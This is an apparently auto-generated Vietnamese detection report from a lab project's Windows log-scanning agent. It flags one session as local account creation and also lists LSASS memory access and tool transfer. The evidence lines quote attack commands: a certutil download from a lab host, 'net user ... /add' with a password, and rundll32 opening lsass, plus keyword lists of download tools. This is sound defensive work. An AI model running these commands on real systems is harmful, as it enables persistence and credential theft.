# Báo cáo quét log Windows (agent ĐACN)

- Thời điểm tạo: 2026-12-07 22:52:06
- Log: `tuan7-t1-chuoi-tan-cong.evtx`
- Chế độ: Có SLM, vòng lặp điều tra, model `phi4-mini:latest`, tối đa 6 lượt
- Cấu hình: ngưỡng 0.5, 3 ứng viên, mẫu chuỗi `mau_chuoi.json` (sha256 `4255be121581`), luật Startup tắt, commit `d76661c`
- 62 sự kiện, 7 phiên, đã xét 7 phiên

## Tổng kết

| Kết luận tấn công | Chưa xác nhận | SLM lỗi | Bình thường (dừng ở bước 2) |
|---|---|---|---|
| 1 | 0 | 0 | 6 |

| Phiên | Máy | Người dùng | Bắt đầu | Kết quả | Kỹ thuật | Điểm |
|---|---|---|---|---|---|---|
| #1 | DACN-LAB | DACN-LAB\lab | 2026-11-24 17:08:04 | Kết luận tấn công | T1136.001 | 0.989 |

## Phiên #1: Kết luận tấn công T1136.001

- Máy `DACN-LAB`, người dùng `DACN-LAB\lab`, LogonId `0x91427`
- 29 sự kiện, 1 cây tiến trình, 2026-11-24 17:08:04.271000 → 2026-11-24 17:12:43.741000 (UTC)
- Lý do: T1136.001 nằm trong ứng viên và đủ dấu vết bắt buộc (bước 5 kiểm chứng đạt).

**Bước 2. Ứng viên** (chuỗi 27 ký hiệu)

- T1136.001 Create Account: Local Account: điểm 0.989
- T1003.001 OS Credential Dumping: LSASS Memory (đánh cắp thông tin đăng nhập từ bộ nhớ LSASS): điểm 0.978
- T1105 Ingress Tool Transfer: điểm 0.974
- Đoạn khớp nhất: `TAO_TIEN_TRINH:whoami.exe > TAO_TIEN_TRINH:cmd.exe > TAO_TIEN_TRINH:reg.exe > SUA_REGISTRY:Run > TAO_TIEN_TRINH:net.exe > TAO_TIEN_TRINH:net1.exe`

**Bước 3. Dấu vết bắt buộc**

- T1136.001: ĐỦ
  - Tạo tài khoản cục bộ: net user ... /add, New-LocalUser
    - `17:10:20.611 [1] net.exe: "C:\WINDOWS\system32\net.exe" user dacntest MatKhauThu123! /add`
    - `17:10:20.635 [1] net1.exe: C:\WINDOWS\system32\net1 user dacntest MatKhauThu123! /add`
- T1003.001: ĐỦ
  - Đọc bộ nhớ lsass.exe (Event 10 có quyền PROCESS_VM_READ, trừ tiến trình hệ thống lúc khởi động)
    - `17:11:16.688 [10] rundll32.exe: C:\WINDOWS\system32\lsass.exe (quyền 0x1410)`
    - `17:11:16.698 [10] rundll32.exe: C:\WINDOWS\system32\lsass.exe (quyền 0x1fffff)`
- T1105: ĐỦ
  - Tải tệp từ xa: certutil -urlcache, bitsadmin /transfer, curl, wget, Invoke-WebRequest, DownloadFile...
    - `17:08:56.336 [1] certutil.exe: "C:\WINDOWS\system32\certutil.exe" -urlcache -split -f http://192.168.159.1:8000/a.txt a.txt`

**Bước 4. Có SLM, vòng lặp điều tra** (dieu_tra.py, phi4-mini:latest, 90.6 giây)

5 lượt, kết thúc: KET_LUAN

| Lượt | Hành động | Tham số | SLM nghĩ | Giây |
|---|---|---|---|---|
| 1 | tra_event_id | {"id": 10} | Xác định các sự kiện liên quan đến hệ thống và mạng, khởi động các ứng dụng, và kiểm tra các thay đổi trong registry. | 38.0 |
| 2 | tra_event_id | {"id": 10} | Xác định các sự kiện liên quan đến hệ thống, mạng, và các tiến trình, đặc biệt là lsass.exe, để tìm dấu vết của việc truy cập bộ nhớ hoặc lấy mật khẩu. | 12.5 |
| 3 | lay_log_quanh | {"thoi_diem": "L5", "phut": 2} | Nhập thông tin chi tiết hơn về sự kiện Sysmon ID 10, đặc biệt là các tiến trình liên quan và quyền truy cập của chúng. | 11.2 |
| 4 | kiem_dau_vet | {"ma": "T1136.001"} | Nhận thấy rằng không có sự kiện mới trong khoảng thời gian gần, nên xem xét các sự kiện khác hoặc các kỹ thuật khác. | 10.3 |
| 5 | ket_luan | {"ma": "T1136.001", "bang_chung": [15, 16]} | Kiểm tra dấu vết bắt buộc của T1136.001 trên phiên, và do dấu vết ở dòng L15, L16, xác định hành vi là hợp lệ hay tấn công. | 18.5 |

**Bước 5. Kiểm chứng T1136.001**: nằm trong ứng viên: có, đủ dấu vết: có

**Bằng chứng**

- `L15: 17:10:20 [1] C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe chạy C:\Windows\System32\net.exe: "C:\WINDOWS\system32\net.exe" user dacntest MatKhauThu123! /add`
- `L16: 17:10:20 [1] C:\Windows\System32\net.exe chạy C:\Windows\System32\net1.exe: C:\WINDOWS\system32\net1 user dacntest MatKhauThu123! /add`

**Cảnh báo** (SLM viết sau khi đã kết luận, không ảnh hưởng kết luận): T1136.001 Create Account: Local Account

- Giải thích: Agent chạy PowerShell, sau đó chạy net.exe với lệnh 'net user dacntest MatKhauThu123!' cho tạo tài khoản cục bộ. Sau đó, chạy net1.exe với lệnh 'net user dacntest MatKhauThu123!' cho tạo tài khoản cục bộ.
- Đề xuất: Kiểm tra các tài khoản mới được tạo, xác định quyền của tài khoản, ghi lại thông tin người dùng và quyền.

## Phiên bình thường có điểm cao nhất (dưới ngưỡng)

| Phiên | Máy | Người dùng | Số sự kiện | Ứng viên cao nhất | Điểm |
|---|---|---|---|---|---|
| #2 | DACN-LAB | NT AUTHORITY\SYSTEM | 8 | T1021.001 | 0.015 |
| #6 | DACN-LAB | DACN-LAB\lab | 1 | T1021.001 | 0.015 |
| #7 | DACN-LAB | DACN-LAB\lab | 1 | T1021.001 | 0.015 |
| #3 | DACN-LAB |  | 14 | T1003.001 | 0.004 |
| #4 | DACN-LAB |  | 8 | T1003.001 | 0.004 |
| #5 | DACN-LAB | DACN-LAB\lab | 1 | - | 0.000 |

